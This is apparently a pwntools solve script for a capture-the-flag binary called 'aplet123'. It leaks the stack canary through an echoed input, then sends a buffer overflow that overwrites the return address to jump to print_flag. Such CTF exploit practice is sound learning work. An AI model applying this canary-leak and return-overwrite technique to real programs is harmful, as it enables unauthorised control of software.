from pwn import *

context.arch='amd64'
LIBC = "/lib/x86_64-linux-gnu/libc.so.6"

p = gdb.debug("./aplet123" , """
            #  b *main
            #  b *main+87
             b *print_flag
            #  c
              """)


libc = ELF(LIBC, checksec=False)
elf = ELF("./aplet123", checksec=False)

welcome_message = p.recvuntil(b"hello")
p.sendline(b"A" * 69 + b"i'm")

leak = p.recvuntil(b", i'm aplet123")
print(f"leak : {leak}")
for i in leak[4:11]:
    print(hex(i))


stack_canary = u64(leak[4:11].rjust(8, b'\x00'))
print("Stack Canary", end=' ')


print(hex(stack_canary))
print(f"print_flag {hex(elf.sym.print_flag)}")
p.sendline(b"A" * 72 + p64(stack_canary) + p64(0xdeadbeaf) +p64(elf.sym.print_flag))
p.sendline(b"bye")
# RBP = p64(0xdeadc0de)
# RETURN_ADDRESS = p64(elf.sym.a + 5)
# p.sendline(b"A" * 512 + RBP + RETURN_ADDRESS)


p.interactive()